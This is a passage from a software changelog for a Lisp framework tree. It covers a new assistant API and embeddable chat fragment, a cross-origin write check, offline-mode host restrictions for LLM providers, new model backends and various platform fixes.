  are `/assistant/helper/api/message` and the rest, and its vendored assets are under the prefix
  too. A request outside the prefix gets 404, and every URL the page, its polls, its stream and
  the embed loader (`praxeon/chat-ui:embed-loader-js`, which now takes `:prefix`) write starts with
  it. Each app keeps its own conversations, sessions and stream tickets, so several apps under
  several prefixes on one origin share none of them, and Stop in one stops only its own turn. The
  default, `""`, serves the app at the root as before. `:dev` is refused with a prefix, and so is
  a prefix that ends with `/` or has characters other than letters, digits, `-`, `_` and `.`.
  With a `:dictionary`, the `lang` cookie a `?lang=` link sets has the prefix as its `Path`, so a
  language chosen in one app does not change the host's or another app's. An app under a prefix
  answers with `X-Frame-Options: SAMEORIGIN` and `Content-Security-Policy: frame-ancestors 'self';
  base-uri 'self'; object-src 'none'` unless a response sets either itself, so the host's own pages
  can show it in an iframe behind `hyperion/server`'s default headers, which forbid framing, and
  no other site's can. With no prefix, the headers are left as they were.

- **`praxeon/assistant`, a new opt-in system: an assistant with personas, served as a JSON API for
  an app's own chat panel** (#1544). `make-assistant` takes `:personas` (a list in the shape of
  `praxeon/persona:persona-choices`, or a function of the request that returns one),
  `:agent-for`, `:conversation-key` and optionally `:backend`; `assistant-app` serves it and
  `wrap-assistant` puts it in front of the host app. Under its prefix, `GET personas` lists the
  personas the request may see, `GET status` answers `{"state", "resets_at"}` from the
  `praxeon/agent-backend` conditions that ended the user's turns (and with `?check=1` from
  `backend-status`, at most once in 30 seconds per backend and one at a time, `*check-seconds*`,
  with a request waiting at most `*check-deadline-seconds*` for it), a request with no user gets
  403 from both, and `p/ID/` is
  each persona's `praxeon/web` service surface, Stop (`api/cancel`) included.
  `clear-backend-state` forgets a user's recorded state. Stop does not yet interrupt a turn run by
  an agent-backend session (#1562).

- **`praxeon/chat-ui:chat-fragment`, a chat an app puts in its own page with no iframe, themed by
  the app** (#1544). `chat-fragment` (`:api`, the path of a `praxeon/web` app with `:surface
  :service` on the page's own site, `:id`, `:labels`, `:csrf-token`), `chat-fragment-css` and `chat-fragment-js` give the HTML, the
  stylesheet and the script. `chat-fragment` refuses an `:api` that starts with `//` or `/\`, is `/`
  alone, ends with `/` or has a control character, and the script makes no request whose full URL is
  on another origin. The fragment uses no Bulma class, and its stylesheet has no rule for
  `html`, `body` or `:root` and no cascade layer. Its colours, font and corners are the custom
  properties `--px-chat-accent`, `--px-chat-accent-text`, `--px-chat-text`, `--px-chat-bg`,
  `--px-chat-reply-bg`, `--px-chat-border`, `--px-chat-font`, `--px-chat-font-size` and
  `--px-chat-radius`, each falling back to Bulma's variable. The script sends messages, shows the
  reply as it is written, shows Stop while a turn runs, and shows every message as text. Every
  POST carries `:csrf-token` as `X-CSRF-Token`; it defaults to `hyperion/csrf:current-token`, so a
  page rendered inside `wrap-csrf` needs nothing more. `window.pxChatStart(element)` connects a
  fragment added after the page loaded.

### Changed

- **`praxeon/web` refuses, with 403, a write from a page of another origin that carries only the
  app's cookies** (#1544). A request other than GET, HEAD or OPTIONS is refused when its
  `Sec-Fetch-Site` is not `same-origin` or, without that header, when its `Origin` does not name
  the request's `Host`, unless it carries an `Authorization: Grant` or `Authorization: Session`
  credential, as the embed surface's loader does. Before, any site could post a form to
  `/api/message` or `/api/cancel` and start or stop a turn in the user's conversation, because the
  browser sends the app's cookies with it. A program that sends neither header is answered as
  before. An app that posts to its chat from a page on another origin without a credential has to
  use the embed surface's grant and session instead.

### Fixed

- **The Codex backend sends no SIGKILL to a process group it has already seen empty, and a cancel
  still interrupts a turn when turn/start's answer has no turn id** (part of #1546). After
  `close-session` sends SIGTERM to the group app-server leaves behind, it stops as soon as the
  group has no member, so an id given to a new group during the wait is not killed. When
  turn/started gives the turn id and turn/start's answer then has none, the id is kept, so
  `cancel-session-turn` sends turn/interrupt and the session stays open instead of being ended.
- **`praxeon/agent-backend/choice:detection-summary` says that consent comes first for an API-key
  setting read from `PRAXEON_AGENT_BACKEND`** (#1594): "Claude Code's API key will be used once
  you agree to per-token billing." Before, it said the key would be used, while `choose-backend`
  still waited for consent.

- **The macOS CI leg runs its browser tests against a copy of Chrome made at the start of the job**
  (#1353), with `scripts/ci-browser-copy.sh`, which points `OURANOS_BROWSER` at the copy after
  checking its signature. Twice, the kernel killed a test's browser with `load code signature
  error 4` for the installed Chrome, and dokimasia's single retry was killed the same way. The
  likely cause is Chrome's updater replacing the installed bundle during the job, which cannot
  reach the copy. `scripts/ci-browser-kill-log.sh` now also says whether the installed Chrome's
  version changed during the job and prints the updater's log lines. An app's own CI on macOS
  can avoid the same failure the same way: copy the browser and set `OURANOS_BROWSER`.

- **`praxeon/web`'s chat page and embed panel show the Stop button (`#px-stop`) only while a turn
  runs** (#1565). Before, it showed with no turn running: the page loads Bulma, whose `.button`
  rule sets `display`, and that beat the browser's own rule for the `hidden` attribute.
  `praxeon/chat-ui:*chat-css*` now starts with `[hidden]{display:none!important}`, so any element
  with the attribute stays hidden on those pages. An app that hid `#px-stop` in its own theme CSS
  to work around this no longer needs to.

## v0.1.8 — 2026-12-19

### An app may have to act

- **`aion/random/openssl` loads libcrypto through `aion/evp`, so a process uses one libcrypto
  and gets one answer to whether FIPS is on** (part of #1535). Before this, each system loaded
  its own copy, and `openssl-fips-enabled-p` could describe a different library from the one
  `aion/evp:fips-enabled-p` described.
  - `aion/evp` exports `load-libcrypto` and `libcrypto-function`. `load-libcrypto` takes an
    optional file name and returns the path it loaded.
  - `aion/evp` now reads `AION_LIBCRYPTO`. When that variable or `load-libcrypto`'s argument
    names a file, only that file is tried. Before, `aion/evp` ignored the variable.
  - Once a libcrypto is loaded, naming a different file signals `aion/evp:evp-unavailable`,
    and `use-openssl-random :library` signals `aion/random:random-source-failed`. Neither loads
    a second library. Files are compared as the system's loader has them loaded, so the full
    path of the loaded file is accepted when it was found by a bare name such as
    `libcrypto.so.3`, and so is a link to it.
  - `aion/random/openssl` now needs OpenSSL 3 or later: a libcrypto without `EVP_MD_fetch` is
    refused. On Linux it no longer tries the unversioned `libcrypto.so`; it tries
    `libcrypto.so.3` and `libcrypto.so.4`, as `aion/evp` does.
  - `aion/random/openssl:load-libcrypto` and `openssl-fips-enabled-p` stay, as thin wrappers
    over `aion/evp`. They return the same values as before: T, or NIL and a reason.
  - `aion/evp` looks each C function up in the loaded file's own handle, not with
    `cffi:foreign-symbol-pointer`, which on SBCL searches every library in the process. Before
    this, a function could be found in another library, such as libssl, or another OpenSSL
    loaded by cl+ssl.
  - An image saved with `save-lisp-and-die` forgets the loaded libcrypto and its addresses when
    it starts. Its first call loads libcrypto again, from `AION_LIBCRYPTO` on the machine it
    runs on when that is set, and signals if that file cannot be loaded. Before, the image kept
    the library it was saved with, so a deployment's `AION_LIBCRYPTO` was ignored for hashing.
  - When `aion/random/openssl` is the random source in a saved image, the first draw in the
    new process loads libcrypto again, and checks FIPS mode again if `use-openssl-random` was
    given `:require-fips t`. If either fails, the draw signals
    `aion/random:random-source-failed`; it never falls back to another source.
  - A file tried as libcrypto and refused, such as one without `EVP_MD_fetch`, is closed again
    only if this load opened it. A library that something else in the process had already
    loaded stays loaded.
  - `openssl-fips-enabled-p`'s reason now says when libcrypto is loaded but does not define
    `EVP_default_properties_is_fips_enabled`, instead of saying it is not loaded.

- **`praxeon`: while `PRAXEON_OFFLINE` is on, a provider sends only to a loopback host or a host
  named in the new setting `PRAXEON_OFFLINE_HOSTS`** (#1459). Any other host signals the new
  condition `praxeon/conditions:offline-host-refused`, when the provider is made and again for
  each request.
  - The check covers every chat, embedding, rerank and image provider, whether made from the
    environment or with `make-instance`, and the Tika parser (`praxeon/tika:make-tika-parser`)
    and the llama-server tokenizer (`praxeon/retrieval:make-llama-server-tokenizer`). A provider
    that sends over HTTP and is made with no URL, such as `:base-url nil`, is refused with reason
    `:unparseable`. An offline deployment whose providers use in-cluster
    service names lists them in `PRAXEON_OFFLINE_HOSTS`, comma-separated. Entries are compared
    with the host exactly, ignoring case.
  - While offline, a listed host that is not loopback is refused, with reason `:proxy`, when
    `HTTPS_PROXY` or `HTTP_PROXY` would carry the request. A request to an allowed host follows
    no redirect.
  - The refusal is not a `provider-request-failed`, so a fallback to another provider does not
    happen.
  - New exports: `praxeon/llm:check-offline-url`, `praxeon/llm:offline-hosts`,
    `praxeon/llm:provider-url`, which returns the URL and whether the provider sends over HTTP
    at all, and the readers `offline-host-refused-host`,
    `offline-host-refused-url` and `offline-host-refused-reason`.
  - Nothing changes while `PRAXEON_OFFLINE` is off.

- **`praxeon/llm`: a provider whose endpoint is loopback follows no redirect and uses no proxy,
  whether or not it was made with `:stay-local t`** (#1341). This covers chat, streamed chat,
  embedding and image providers, the llama-server tokenizer
  (`praxeon/retrieval:make-llama-server-tokenizer`), which sends a section's text, and the Tika
  parser (`praxeon/tika:make-tika-parser`), which sends the whole document. Before, such a provider followed a redirect to another path or
  another loopback port, re-sending the request body, and sent an `https` request to `localhost`
  through `HTTPS_PROXY`, unless it was made with `:stay-local t`.
  - A `3xx` from a local server now signals `praxeon/conditions:provider-request-failed`. An app
    whose local server redirects, for example from `/v1` to `/v1/`, sets the provider's base URL
    to the address the server redirects to.
  - An app that reached a local server through a proxy on purpose can no longer do so.
  - A provider made with `:stay-local t` whose local server redirects to a host that is not
    loopback still signals `aion/http-client:stay-local-refused`, naming the target, and not
    `provider-request-failed`, so a fallback to another provider does not happen. The check is
    the new exported interceptor `praxeon/llm:stay-local-redirect-interceptor`. A relative
    `Location` is on the server's own host even when its query holds a URL, as in
    `/v1/x?next=https://example.com/`, so that redirect is an ordinary `provider-request-failed`.
  - The new exported function `praxeon/llm:local-request-arguments` returns the
    `aion/http-client:make-request` arguments a provider's request is made with: `:stay-local t`
    and `:follow-redirects 0` for a loopback URL, decided by the rule of
    `praxeon/llm:endpoint-loopback-p` with no DNS lookup, and the provider's own `:stay-local`
    otherwise.
  - An app that worked around #1341 by turning off redirects or by using `http` for a local
    provider no longer needs to.
  - A streamed completion was not affected: its connection was already opened directly, with
    no proxy and no redirects.

- **On `hyperion/server-uv`, a request gets 503 at once when open SSE streams hold every worker,
  instead of waiting with no answer until a stream ends** (#1447). A `text/event-stream`
  response's body runs on a worker and does not return while the stream is open, so a server
  can hold as many open SSE streams as it has workers: 2 by default
  (`hyperion/server:default-workers`). Before this change, the next requests waited in the
  pool's queue (`aion/pool`'s `*default-queue-limit*`, 256), so two browser tabs on a page with
  one SSE stream each left the default server answering nothing else. Now
  `hyperion/server-uv:pool-dispatch` answers `*busy-response*` (503, `Retry-After: 1`) while
  streams hold every worker. A stream whose request was admitted but which finds every worker
  taken when its handler returns gets the same 503 before its head is written, and its
  connection is closed. The
  server logs "SSE streams hold every worker" at warn when the last worker is taken. An app
  whose pages hold SSE streams open sets `:workers` to at least the number of streams it
  expects to be open at once, plus the workers its other requests need. WebSockets are not
  affected, because an idle one holds no worker. `pool-dispatch` now returns a funcallable
  instance rather than a plain closure; it is still a function and is called the same way. The
  hyperion user guide has a section, "How many SSE streams `:uv` can hold open".

- **`praxeon/llm`: an OpenAI-compatible chat or embedding provider no longer defaults to
  `qwen2.5`, `text-embedding-3-small` or Ollama's `http://localhost:11434/v1`; a missing setting
  signals `praxeon/conditions:missing-provider-setting`** (#1455). Before this change, a
  deployment that left a setting out reached Ollama's port and asked for one of those models by
  name. Now:
  - the `openai`, `ollama`, `openrouter` and new `llama-cpp` backends have no default chat model
    (`%oai-default-model` returns NIL for them), and no default embedding model;
  - the generic `openai` backend has no default base URL, for chat or embeddings: its entry in
    `+openai-compatible-impls+` is NIL, and `%default-base-url`, `make-openai-from-env`,
    `make-openai-embeddings-from-env` and the `openai-compatible-embeddings` class no longer fall
    back to Ollama's address. vLLM is served as `openai` with its own `PRAXEON_LLM_BASE_URL`;
  - `ollama` still defaults to `http://localhost:11434/v1`, and `openrouter` still defaults to
    `https://openrouter.ai/api/v1`, but neither has a default model any more. `meta`,
    `openai-responses`, Anthropic and Voyage keep both their default addresses and their default
    models.

  An app that relied on a default sets `PRAXEON_<IMPL>_MODEL` or `PRAXEON_LLM_MODEL` for chat,
  `PRAXEON_EMBED_MODEL` or `PRAXEON_<IMPL>_EMBED_MODEL` for embeddings, and
  `PRAXEON_OPENAI_BASE_URL`, `PRAXEON_LLM_BASE_URL` or `PRAXEON_EMBED_BASE_URL` for the `openai`
  backend. Code that makes `openai-compatible` or `openai-compatible-embeddings` directly passes
  `:model`, and `:base-url` for `openai`. The new condition's readers are
  `missing-provider-setting-impl`, `-role`, `-setting`, `-variables` and `-offline`, and its
  report lists the variables that would supply the setting, as `missing-provider-key` does for
  a key.

- **`praxeon/llm` has a `llama-cpp` backend, for llama.cpp's `llama-server`, and an offline mode,
  `PRAXEON_OFFLINE`** (#1455).
  - `llama-cpp` serves chat (`PRAXEON_LLM_IMPL=llama-cpp`) and embeddings
    (`PRAXEON_EMBED_IMPL=llama-cpp`). Its settings are `PRAXEON_LLAMA_CPP_MODEL`,
    `PRAXEON_LLAMA_CPP_EMBED_MODEL`, `PRAXEON_LLAMA_CPP_BASE_URL` (default
    `http://127.0.0.1:8080/v1`, llama-server's own address) and `PRAXEON_LLAMA_CPP_API_KEY`.
  - While `PRAXEON_OFFLINE` is `1`, `true`, `yes` or `on`, a chat, embedding or rerank provider
    made without a model named for it signals `missing-provider-setting`, with `-offline` true,
    instead of using any backend's default model. This holds for a provider made with
    `make-instance` as well as one made from the environment: `anthropic`, `voyage-embeddings`
    and `voyage-reranker` without `:model` signal too. `praxeon/llm:offline-p` reads the
    setting.
  - An embedding or rerank backend whose name has a hyphen now reads variables with an
    underscore in its place, as chat settings already did (`%env-name`):
    `PRAXEON_LLAMA_CPP_EMBED_MODEL`, not `PRAXEON_LLAMA-CPP_EMBED_MODEL`.
  - The praxeon user guide has a section, "A local llama.cpp server (`llama-cpp`), and offline
    mode", with the flags llama-server should run with for this service.

- **`mnemosyne` no longer loads a database driver; each backend is a system an app adds to its
  `:depends-on`** (#1427). An app that connects to SQLite adds `"mnemosyne/sqlite"`, an app that
  connects to Postgres adds `"mnemosyne/postgres"`, and an app that uses both adds both. No other
  code in the app changes. The reason is the size of a delivered image: `mnemosyne` used to depend
  on both `dbd-sqlite3` and `dbd-postgres`, so an app that only used SQLite carried the Postgres
  client, measured at about 28 MB of heap.
  - An app that adds neither still builds. Its first `mnemosyne/conn:connect` then signals
    `mnemosyne/conn:db-driver-not-loaded`, a subtype of `db-error`, whose report names the system
    to add. Its readers are `db-driver-not-loaded-backend` (`"sqlite"` or `"postgres"`) and
    `db-driver-not-loaded-system` (`"mnemosyne/sqlite"` or `"mnemosyne/postgres"`). `connect`
    does not let cl-dbi load the driver by name, because cl-dbi does that through ASDF, and a
    delivered image has no ASDF source tree.
  - The package `mnemosyne/sqlite-library` (`loaded-library`, `describe-loaded-library`) is now
    in `mnemosyne/sqlite`, and `dbd-sqlite3` and `cffi` arrive through that system rather than
    through `mnemosyne`. `dbd-postgres` arrives through `mnemosyne/postgres`.
  - `mnemosyne/test-template` now depends on `mnemosyne/sqlite`, so an app's test system that
    loads it gets SQLite without naming it.
  - Tree systems that use a database load neither backend themselves: `hyperion/session-db`,
    `hyperion/auth-db`, `hyperion/db-connection`, `hyperion/list-db`,
    `hyperion/notifications-db`, `praxeon/memory-db`, `praxeon/results-db`, `praxeon/retrieval`,
    `mnemosyne/jobs`, `dokimasia/mnemosyne` and `dokimasia/hyperion`. The app that uses them
    chooses. Their test systems load both.
  - `cons init NAME --template web --db sqlite` puts `"mnemosyne/sqlite"` in the new project's
    dependencies, and `--db postgres` puts `"mnemosyne/postgres"`. A project made before this
    change adds the line itself.

- **`openai-compatible` sends its output-token limit as `max_completion_tokens` to OpenAI's own
  API, and as `max_tokens` to every other server** (#1434). OpenAI's GPT-5 and o-series models
  refused `max_tokens` on Chat Completions with HTTP 400 `unsupported_parameter`, so every
  completion through `openai-compatible` failed for them. `llm:openai-request-body`, and the
  streamed request, which sends the same body, now pick the field by the host of the provider's
  base URL: `api.openai.com` (the list is `+max-completion-tokens-hosts+`) gets
  `max_completion_tokens` for every model, since OpenAI's reference deprecates `max_tokens` there,
  and Ollama, OpenRouter, Meta and any other server keep `max_tokens` as before. The `"openai"`
  backend's default base URL is a local server, so the backend name does not decide it.
  - `"max_completion_tokens"` is now in `+openai-built-fields+`, so `:extra-body` and
    `PRAXEON_<IMPL>_EXTRA_BODY` cannot set it and signal `invalid-extra-body` if they try. An app
    that added it as an extra field to reach OpenAI drops that field.
  - A `:temperature` is still sent as given, to every model. Some of OpenAI's reasoning models
    refuse a temperature other than the default; the service's HTTP 400 names the parameter, and
    an app that sets one for such a model stops setting it.
  - `openai-responses` is unchanged: it already sends `max_output_tokens`.

- **An executable built from the `cli`, `agent` or `web` template passes `--help` and
  `--version` to the app, and its build names any library the SBCL runtime links from outside
  the operating system** (#1429). The `scripts/build-<name>.lisp` that `cons init` wrote for these
  three templates called `sb-ext:save-lisp-and-die` without `:save-runtime-options`, so SBCL's
  runtime read the command line first: `bin/<name> --help` printed SBCL's usage and
  `bin/<name> --version` printed `SBCL 2.6.10`, and the app's `main` never ran. The script now
  loads the Ouranos tree's `scripts/dump-image.lisp`, calls
  `ouranos-dump:warn-about-runtime-libraries`, and dumps with `ouranos-dump:dump-executable`.
  The warning matters on macOS with Homebrew's SBCL, whose runtime links
  `/opt/homebrew/opt/zstd/lib/libzstd.1.dylib`: a binary dumped from it starts only on a Mac with
  Homebrew's zstd. `ouranos-dump:runtime-libraries-outside-the-os` returns the list. An app made
  from one of these templates before this change regenerates `scripts/build-<name>.lisp` with
  `cons init`, or replaces its `uiop:call-image-dump-hook` and `sb-ext:save-lisp-and-die` forms
  with the three forms at the end of the new template.

- **The `cli` template works around clingon's tree walk, which added later sibling commands to
  every command that has sub-commands** (#1430). The clingon in the pinned Quicklisp dist,
  `clingon-20260101-git`, validates the command tree by `nconc`ing onto each command's own
  sub-command list, so after `clingon:run` or `clingon:command-tree`, `app sub --help` lists
  unrelated top-level commands. A project made with `cons init --template cli` now has, in
  `src/<name>.lisp`, an `:around` method on `clingon.command:command-sub-commands` that returns
  `(copy-list (call-next-method))`. An app made from the `cli` template before this change, or any
  app that uses clingon sub-commands with this dist, adds the same method. clingon fixed this
  upstream in commit `bdbed39`; the method can go once the Quicklisp pin is 2026-11-29 or later.
- **hyperion/desktop: native open, save-as and folder dialogs on macOS** (#1423). On macOS,
  `window.hyperionDialog` now shows `NSOpenPanel` (`open`, `open-many`, `folder`) or `NSSavePanel`
  (`save`) as a sheet on the app's window, where it used to answer `{error: "unavailable"}`.
  `hyperion/desktop:dialogs-available-p` is true there while `run-app` shows the window, and
  `run-app` passes `--dialogs` to hyperion-view on macOS as it does on Windows. Rebuild
  `hyperion-view` to get this: an older macOS build still answers `unavailable` while
  `dialogs-available-p` says the page has a dialog. The panel shows `title` as its message line,
  because a sheet has no title bar. macOS panels have no list of filters to choose from, so an open
  panel accepts the files any filter accepts, or any file when a filter is `"*"`. A save panel adds
  the first filter's first extension to a name typed without one when it is its file type's usual
  extension, such as `html`; for another spelling, such as `htm`, hyperion-view adds it to the
  request's `name` instead, because a panel restricted to the type would write `.html`. **On macOS,
  `folder` is now an absolute path, and a drive path such as `C:\Users` is refused**:
  `dialog-request-json` and `dialog-onclick` signal `dialog-request-refused` with reason `:folder`,
  as hyperion-view does. A path under `/net` or `/Network` is refused too, because the automounter
  mounts the server such a path names. So is a path whose first component, or the one after
  `/System/Volumes/Data`, is not ASCII, because APFS folds some such names onto `net` and `Network`.
  hyperion-view follows the folder's symbolic links before the panel opens, and leaves the panel
  where it last was when one leads to a refused path. An app that passes a Windows folder on every
  OS passes it on Windows only. `hyperion-view --dialog-folder FOLDER` prints where a panel asked to
  open in FOLDER opens, and `--dialog-save-extension EXT` who adds a save filter's extension.
  Windows and Linux are unchanged.
- **The appearance cookie is HttpOnly, and `make-cookie-appearance-store` takes `:secure`**
  (#1116). The `cookie-appearance-store` from `hyperion/appearance` now writes
  `appearance=<theme>.<contrast>.<look>; Path=/; Max-Age=31536000; SameSite=Lax; HttpOnly`, so a
  page's scripts can no longer read or change it through `document.cookie`. Nothing in hyperion
  reads it from script: the server reads it with `read-appearance`, and
  `hyperion/kit/appearance`'s picker learns a change from the `hy-appearance` event in
  `HX-Trigger`. An app whose own script read the `appearance` cookie must use that event or ask
  its server instead. `(make-cookie-appearance-store :secure t)` adds `Secure`, so the browser
  sends the cookie over https only. It is off by default, because a browser does not send a
  Secure cookie over plain http to any host but localhost, and an app served that way would lose
  the setting.
- **The tree moves to SBCL 2.6.11** (#1405). `SBCL_VERSION` in `scripts/versions.env` is
  `2.6.11`, with new `SBCL_SHA256_X86_64_LINUX`, `SBCL_SHA256_X86_64_WINDOWS` and
  `SBCL_SHA256_ARM64_WINDOWS` values, and `sbcl.pin` names tag `sbcl-2.6.11` at commit
  `deb779f4`, so the macOS CI leg builds 2.6.11. `scripts/setup.sh --check` reports an
  installed 2.6.10 as missing. To move a machine to 2.6.11:
  - Linux x86-64: run `scripts/setup.sh` again; it installs the pinned build alongside the old one.
  - macOS: setup keeps an SBCL it finds, so follow the fix `scripts/setup.sh --check` prints:
    build 2.6.11 with `scripts/build-sbcl.sh --skip-tests`, run `install.sh` from its tarball
    with `INSTALL_ROOT`, and put that prefix's `bin` first on `PATH`.
  - Windows: `scripts/setup.ps1` also keeps an SBCL it finds, so uninstall SBCL 2.6.10 first,
    then run `scripts/setup.ps1`.
  The Linux binary still needs glibc 2.38. SBCL's NEWS for 2.6.11 removes
  `SB-EXT:READER-PACKAGE-DOES-NOT-EXIST` and unexports `SB-EXT:NAME-CONFLICT-FUNCTION`,
  `SB-EXT:MAKE-WEAK-VECTOR`, `SB-EXT:WEAK-VECTOR-P` and `SB-SYS:WITH-INTERRUPT-BINDINGS`; this
  tree uses none of them, and an app that does has to change.
  - **On macOS, `aion.asd` compiles dexador's `src/backend/usocket.lisp` with
    `dexador.backend.usocket::make-ssl-stream` declared `notinline`** (#1398). With
    `:dexador-no-ssl`, SBCL 2.6.11 derives that function's result type as `NIL`, and the call to
    it in the same file then fails when the function returns, so `aion/http-client`'s
    replacement in `macos-tls.lisp` failed every https request with "A function with declared
    result type NIL returned". A dexador compiled on macOS by 2.6.11 before this change is still
    cached with the failing call: delete dexador's compiled files.

- **praxeon/llm: a provider for OpenAI's Responses API, `openai-responses`** (part of #1373).
  OpenAI's GPT-6 models refuse function tools on Chat Completions, so `openai-compatible` cannot
  run an agent with tools on them. A consuming app measured this on 2026-11-28; praxeon did not.
  - The new class `praxeon/llm:openai-responses` is selected with `PRAXEON_LLM_IMPL=openai-responses`.
  - Its settings are `PRAXEON_OPENAI_RESPONSES_{API_KEY,MODEL,BASE_URL,EXTRA_BODY,REASONING_EFFORT}`,
    and the key is required. `PRAXEON_OPENAI_*` is not read.
  - It supports tool calls, tool choice, streaming, usage, structured output through `text.format`,
    and `provider-request-failed` with the body.
  - It sends `store: false` and never `previous_response_id`.
  - It returns reasoning items with each tool call as `tool-call-provider-items`, kept on the
    tool-use part as `:provider-items` (`tool-use-part` takes it as an optional fifth argument), and
    sends them back unchanged. An app that stores an agent's history and reads it back has to keep
    `:provider-items`.
  - `openai-compatible` and `openai-responses` now share a base class, `openai-connection`. Nothing
    changes for an app using `openai-compatible`.
  - A backend name with a hyphen maps to an underscore in its `PRAXEON_<IMPL>_` variables. No
    other backend's name has a hyphen (`anthropic`, `meta`, `ollama`, `openai`, `openrouter`), so
    no existing variable name changes.
  - `generate-structured` forces a tool call on `openai-responses`, as on `openai-compatible`.
    Whether the GPT-6 models accept a forced function on the Responses API has not been checked.

- **praxeon/llm: tool calls to Gemini's OpenAI-compatible endpoint keep their thought signature**
  (#1368). An agent with tools, using `llm:openai-compatible` with `:impl "openai"` against
  `https://generativelanguage.googleapis.com/v1beta/openai`, failed with HTTP 400 on the step after
  its first tool call, because praxeon dropped each tool call's `extra_content`, where Google puts
  `google.thought_signature`. A tool call's `extra_content` is now kept as
  `praxeon/llm:tool-call-extra-content`, and on the history's tool-use part as `:extra-content`
  (`praxeon/llm:tool-use-part` takes it as an optional fourth argument). It is sent back unchanged
  with that call on every later request, with and without streaming. An app that stores an agent's
  history and reads it back has to keep `:extra-content`; an app that switched to another provider
  because of this failure can switch back. Also, `provider-request-failed` now reads the error
  type and code from Google's error body, a one-element array, taking `status` as the type, so
  such a failure is logged as `HTTP 400, INVALID_ARGUMENT, code 400` rather than by the body's
  length alone. The service's message stays off the log line; the praxeon user guide shows how to
  read it from `provider-request-failed-body`.

- **praxeon/llm: `openai-compatible` takes `:reasoning-effort`, sent as `reasoning_effort`**
  (part of #1373). Set it with `:reasoning-effort "none"` or with
  `PRAXEON_<IMPL>_REASONING_EFFORT`; a provider without it sends the request it sent before. The
  value is not checked against a list, because it differs per model; a value that is not a string
  signals the new `praxeon/conditions:invalid-provider-setting` when the provider is made.
  `reasoning_effort` is now a field praxeon builds, so an app that set it through `:extra-body`
  gets `invalid-extra-body` and sets it with `:reasoning-effort` instead. This lets OpenAI's
  gpt-5.6-sol use function tools on Chat Completions with `"none"`, which a consuming app measured
  on 2026-11-28; the GPT-6 models refuse that value and need the Responses API.

- **praxeon/llm: `generate-structured` works on Claude Opus 5.5, Sonnet 5.5, Fable 5.1 and 5.2
  and Mythos 5.1 and 5.2** (#1370). Those models answer HTTP 400 to a forced tool choice, which
  `generate-structured` used on every Anthropic model, so memory condensing (`praxeon/distil`),
  the observer's support check and reflector, the eval judge and the claude-code hook failed on
  them. Anthropic documents the 400; it was not measured here.
  - `praxeon/llm::+anthropic-no-forced-tool-choice-models+` lists their ids, matched by prefix.
  - For those models, `supports-tool-choice-p` is now false, and `supports-response-format-p` is
    true for `anthropic`. So `generate-structured` sends the schema as `output_config.format`
    and no tools.
  - `honours-tool-choice-none-p` is true for every Anthropic model, so the actor's wrap-up step
    still sends `:none`.
  - `check-tool-choice` now allows `:none` wherever `honours-tool-choice-none-p` is true. A forced
    choice passed to `complete` for one of these models signals `tool-choice-unsupported` before
    anything is sent.
  - The schema sent is a copy, with `minimum`, `maxLength`, `maxItems` and the other keywords
    Anthropic refuses moved into the field's description, and `additionalProperties: false`
    added to objects with `properties`.
  - A schema that cannot be sent is refused with `unsendable-schema` before the first request;
    the praxeon user guide lists which. An app whose schemas have an object with no `properties`
    must give it some before using these models.
  - An app that sends `output_config` through `:extra-body` keeps it; a `format` in it is refused
    on a structured request.
  - Older models, such as Claude Sonnet 5, keep the forced tool call.

- **hyperion/desktop: `run-app` places the window and honours `:placement-file` on Linux**
  (#485). Before, Linux left the window where the window manager put it and ignored
  `:placement-file`. hyperion-view now opens the window centred in its monitor's work area,
  shrunk to fit when it is larger, and `:placement-file PATH` keeps the window's position, size
  and maximised state in PATH and restores them the next time, moved into the monitor the saved
  rectangle overlaps most, as on macOS. A window that was maximised reopens maximised, and
  unmaximising it goes back to the size it had before. Under a Wayland session the window is
  shrunk to fit and keeps its saved size and maximised state, but the compositor decides where it
  opens, because Wayland does not let an application position its window; X11 and XWayland get
  the position too. `hyperion-view --report-placement` and `--exercise-placement` now work on
  Linux, and the report names the backend (`x11` or `wayland`). Rebuild `hyperion-view` to get
  this. A GTK 4 build of the launcher still places nothing.

- **praxeon/chat-ui: the composer clears the message only after its post succeeds** (#1335).
  `praxeon/chat-ui:composer` no longer resets the form on submit; it resets on
  `htmx:afterRequest` when the request succeeded and came from the form itself. A message the host
  refuses, with a 4xx or 5xx response, stays in the box. An app that relied on the box being
  cleared after a refused post clears it itself.

- **praxeon/web and praxeon/chat-ui: the agent's replies render no images and no links by
  default** (#1119, the maintainer's ruling of 2026-11-14). An image in a reply now shows as its
  alt text and is not fetched, and a link shows as its text with no `href`, because a browser
  fetches an image as soon as it is shown and a reply can repeat text from elsewhere.
  `praxeon/chat-ui:assistant-bubble` takes `:images` and `:links`, passed to
  `hyperion/markdown:render`, and defaults to `:images nil :links :text`; the error bubble of a
  failed turn uses the same default. To keep the earlier rendering, pass `:trusted-replies t` to
  `praxeon/web:start`, `serve-forever` or `make-app`, or `:images t :links t` to
  `assistant-bubble`. `praxeon/chat-ui:user-bubble` takes the same two keys and still renders
  images and links by default. A Content-Security-Policy for `hyperion/desktop` webviews is not
  part of this change.

- **hyperion/appearance: a link text token, which Bulma's links now use** (#1281). The token
  table has `:link-text`, written as `--hy-link-text`: `#2942ff` (light, Bulma's own light link
  colour), `#8f9cff` (dark), `#0015b8` (light, high contrast) and `#a8b2ff` (dark, high contrast).
  `appearance-css` sets Bulma's `--bulma-link-text`, `--bulma-link-text-hover` and
  `--bulma-link-text-active` to it on `html:root` (`*bulma-link-properties*`), and gives
  `.has-text-link` its colour with `!important`, in every theme, contrast and look. Bulma's own
  dark link colour, `#7585ff`, is 4.25:1 on hyperion's dark header gradient, below WCAG AA, and
  `.has-text-link`'s fixed `#4258ff` fails on hyperion's surfaces in every scheme. A page that
  serves `appearance-css` shows its links in the new colour in the dark and high-contrast
  schemes; a breadcrumb's links no longer change colour on hover or when pressed.
  `appearance-contrast-failures` checks `:link-text` at 4.5:1 against `:surface`,
  `:surface-raised` and `:header` (`*link-text-backgrounds*`), so an app's own table whose
  surfaces do not pass with hyperion's link value gets new failures in its own contrast test; it
  gives `:link-text` in that scheme's plist to `make-appearance-table`. The token must be a colour,
  not a gradient.
- **hyperion/appearance: a plain link is underlined on hover and while pressed** (#1363).
  `appearance-css` adds `:root a:is(:hover, :active):not(...) { text-decoration: underline; }`.
  Since #1281 a link keeps `--hy-link-text` in those states, and Bulma gives a plain link no
  other hover change, so the underline is what shows them. It covers breadcrumb links and
  `.has-text-link`. It leaves out the Bulma components whose element is an `a` but which show
  hover their own way: `.button`, `.tag`, `.delete`, `.dropdown-item`, `.navbar-item`,
